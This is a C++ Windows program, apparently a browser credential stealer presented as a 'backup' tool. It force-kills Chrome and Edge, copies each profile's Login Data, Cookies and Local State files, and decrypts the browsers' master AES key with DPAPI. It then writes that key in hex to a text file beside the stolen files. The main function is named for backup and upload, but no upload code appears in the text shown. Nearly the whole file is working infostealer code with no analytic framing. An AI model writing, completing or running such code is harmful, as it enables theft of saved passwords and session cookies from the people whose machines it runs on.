#include <windows.h>
#include <iomanip>
#include <iostream>
#include <string>
#include <vector>
#include <intrin.h>
#include <tlhelp32.h>
#include <fstream>
#include <filesystem>
#include <thread>
#include <chrono>
#include <set>
#include <regex>
#include <sstream>
#include <algorithm>
#include <winhttp.h>
#include <wincrypt.h>

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "crypt32.lib")

namespace fs = std::filesystem;

// ==== decode base64 ====

std::vector<BYTE> Base64Decode(const std::string &base64) {
    DWORD decodedLen = 0;
    if (!CryptStringToBinaryA(base64.c_str(), 0, CRYPT_STRING_BASE64, nullptr, &decodedLen, nullptr, nullptr)) {
        return {};
    }
    std::vector<BYTE> decodedData(decodedLen);
    if (!CryptStringToBinaryA(base64.c_str(), 0, CRYPT_STRING_BASE64, decodedData.data(), &decodedLen, nullptr, nullptr)) {
        return {};
    }
    return decodedData;
}

// ==== decode dpapi ====

bool decryptDPAPI(const std::vector<BYTE>& encrypted_data, std::vector<BYTE>& decrypted_data) {
    DATA_BLOB in_blob;
    in_blob.pbData = const_cast<BYTE*>(encrypted_data.data());
    in_blob.cbData = (DWORD)encrypted_data.size();

    DATA_BLOB out_blob;

    BOOL res = CryptUnprotectData(&in_blob, NULL, NULL, NULL, NULL, 0, &out_blob);
    if (!res) {
        return false;
    }

    decrypted_data.assign(out_blob.pbData, out_blob.pbData + out_blob.cbData);
    LocalFree(out_blob.pbData);
    return true;
}

// ==== kill broswsers processes ====

std::set<DWORD> findProcessPIDs(const std::wstring &procName) {
    std::set<DWORD> pids;
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) return pids;

    PROCESSENTRY32W pe{};
    pe.dwSize = sizeof(pe);
    if (Process32FirstW(hSnap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, procName.c_str()) == 0) {
                pids.insert(pe.th32ProcessID);
            }
        } while (Process32NextW(hSnap, &pe));
    }
    CloseHandle(hSnap);
    return pids;
}

bool terminateProcessesByName(const std::wstring &procName) {
    bool anyKilled = false;
    auto pids = findProcessPIDs(procName);
    for (DWORD pid : pids) {
        HANDLE hProc = OpenProcess(PROCESS_TERMINATE | SYNCHRONIZE, FALSE, pid);
        if (hProc) {
            TerminateProcess(hProc, 0);
            anyKilled = true;
            CloseHandle(hProc);
        }
    }
    return anyKilled;
}

bool waitForProcessesExit(const std::wstring &procName, int timeoutMs = 10000, int pollMs = 250) {
    auto start = std::chrono::steady_clock::now();
    while (true) {
        auto pids = findProcessPIDs(procName);
        if (pids.empty()) return true;
        auto now = std::chrono::steady_clock::now();
        if (std::chrono::duration_cast<std::chrono::milliseconds>(now - start).count() > timeoutMs) {
            return false;
        }
        std::this_thread::sleep_for(std::chrono::milliseconds(pollMs));
    }
}

// ==== doing the backup ====

void ensure_dir(const fs::path &p) {
    if (!fs::exists(p)) fs::create_directories(p);
}

int copy_file_safe(const fs::path &src, const fs::path &dst) {
    try {
        if (!fs::exists(src)) {
            return 1;
        }
        ensure_dir(dst.parent_path());
        fs::copy_file(src, dst, fs::copy_options::overwrite_existing);
        return 0;
    } catch (...) {
        return 2;
    }
}

void backup_local_state(const fs::path &userDataDir, const std::string &browserName, const fs::path &backupRoot) {
    fs::path localStatePath = userDataDir / "Local State";
    fs::path dest = backupRoot / browserName / "Local State";
    copy_file_safe(localStatePath, dest);
}

void backup_login_data(const fs::path &userDataDir, const std::string &browserName, const fs::path &backupRoot) {
    if (!fs::exists(userDataDir) || !fs::is_directory(userDataDir)) return;

    std::regex profileRegex(R"(^(Default$|Profile \d+$))", std::regex::icase);
    for (const auto &entry : fs::directory_iterator(userDataDir)) {
        if (!entry.is_directory()) continue;
        std::string folderName = entry.path().filename().string();
        if (!std::regex_match(folderName, profileRegex)) {
            fs::path maybeLogin = entry.path() / "Login Data";
            if (!fs::exists(maybeLogin)) continue;
        }
        fs::path loginDataPath = entry.path() / "Login Data";
        if (!fs::exists(loginDataPath)) continue;
        fs::path dest = backupRoot / browserName / "LoginData" / folderName / "Login Data";
        copy_file_safe(loginDataPath, dest);
    }
}

void backup_cookies(const fs::path &userDataDir, const std::string &browserName, const fs::path &backupRoot) {
    if (!fs::exists(userDataDir) || !fs::is_directory(userDataDir)) return;

    for (auto &entry : fs::directory_iterator(userDataDir)) {
        if (!entry.is_directory()) continue;
        fs::path profileDir = entry.path();
        fs::path cookiesFile = profileDir / "Network" / "Cookies";
        if (!fs::exists(cookiesFile)) continue;
        std::string profileName = profileDir.filename().string();
        fs::path dest = backupRoot / browserName / "Cookies" / profileName / "Cookies";
        copy_file_safe(cookiesFile, dest);
    }
}

// ==== reading files ====

std::string read_file_binary(const fs::path &path) {
    std::ifstream file(path, std::ios::binary);
    if (!file) return {};
    return std::string(std::istreambuf_iterator<char>(file), {});
}

// ==== saving the decoded key to txt file ====

void saveDecryptedKeyToFile(const fs::path& backupRoot, const std::string& browserName, const std::vector<BYTE>& decryptedKey) {
    fs::path filePath = backupRoot / "aes_decrypted_keys.txt";
    std::ofstream out(filePath, std::ios::out | std::ios::app);
    if (!out) {
        return;
    }

    out << browserName << ": ";
    for (BYTE b : decryptedKey) {
        //  ensure that each byte is always written with two Hex characters
        out << std::hex << std::setw(2) << std::setfill('0') << (int)b;
    }
    out << std::endl;
    out.close();
}


// ==== decoding the aes from the json ====

std::string extractEncryptedKey(const std::string& text) {
    const std::string keyName = "\"encrypted_key\"";
    size_t pos = text.find(keyName);
    if (pos == std::string::npos) return "";

    pos = text.find(":", pos);
    if (pos == std::string::npos) return "";

    pos = text.find("\"", pos);
    if (pos == std::string::npos) return "";

    size_t end = text.find("\"", pos + 1);
    if (end == std::string::npos) return "";

    return text.substr(pos + 1, end - pos - 1);
}

// ==== Perform the backup and upload process ====

void runBackupAndUpload() {
    std::vector<std::wstring> procs = { L"chrome.exe", L"msedge.exe" };
    for (auto &p : procs) {
        terminateProcessesByName(p);
        waitForProcessesExit(p);
    }

    wchar_t compName[MAX_COMPUTERNAME_LENGTH + 1];
    DWORD size = MAX_COMPUTERNAME_LENGTH + 1;
    if (!GetComputerNameW(compName, &size)) {
        std::cout << "failed to get the device name\n";
        return;
    }
    std::wstring computerName(compName);

    const char *localAppData = std::getenv("LOCALAPPDATA");
    if (!localAppData) {
        std::cout << "Environment variable not found LOCALAPPDATA\n";
        return;
    }

    const char* userProfile = std::getenv("USERPROFILE");
    fs::path backupRoot = fs::path(userProfile) / "Documents" / "program_backup";
    ensure_dir(backupRoot);

    ensure_dir(backupRoot);

    fs::path chromeUserData = fs::path(localAppData) / "Google" / "Chrome" / "User Data";
    fs::path edgeUserData = fs::path(localAppData) / "Microsoft" / "Edge" / "User Data";

    backup_local_state(chromeUserData, "Chrome", backupRoot);
    backup_login_data(chromeUserData, "Chrome", backupRoot);
    backup_cookies(chromeUserData, "Chrome", backupRoot);

    backup_local_state(edgeUserData, "Edge", backupRoot);
    backup_login_data(edgeUserData, "Edge", backupRoot);
    backup_cookies(edgeUserData, "Edge", backupRoot);

    fs::path chromeLocalStatePath = chromeUserData / "Local State";
    if (fs::exists(chromeLocalStatePath)) {
        std::ifstream lsFile(chromeLocalStatePath);
        std::stringstream buffer;
        buffer << lsFile.rdbuf();
        std::string jsonText = buffer.str();
        std::string encrypted_key_b64 = extractEncryptedKey(jsonText);

        if (!encrypted_key_b64.empty()) {
            std::vector<BYTE> encrypted_key = Base64Decode(encrypted_key_b64);
            if (encrypted_key.size() > 5) {
                std::vector<BYTE> trimmed_key(encrypted_key.begin() + 5, encrypted_key.end());
                std::vector<BYTE> decrypted_key;
                decryptDPAPI(trimmed_key, decrypted_key);
                saveDecryptedKeyToFile(backupRoot, "chrome", decrypted_key);
            }
        }
    }

    fs::path edgeLocalStatePath = edgeUserData / "Local State";
    if (fs::exists(edgeLocalStatePath)) {
        std::ifstream lsFile(edgeLocalStatePath);
        std::stringstream buffer;
        buffer << lsFile.rdbuf();
        std::string jsonText = buffer.str();
        std::string encrypted_key_b64 = extractEncryptedKey(jsonText);

        if (!encrypted_key_b64.empty()) {
            std::vector<BYTE> encrypted_key = Base64Decode(encrypted_key_b64);
            if (encrypted_key.size() > 5) {
                std::vector<BYTE> trimmed_key(encrypted_key.begin() + 5, encrypted_key.end());
                std::vector<BYTE> decrypted_key;
                decryptDPAPI(trimmed_key, decrypted_key);
                saveDecryptedKeyToFile(backupRoot, "edge", decrypted_key);
            }
        }
    }

    std::cout << "done\n";
}

int main() {
    std::thread t1(runBackupAndUpload);

    t1.join();

    std::cout << "done it\n";

    return 0;
}
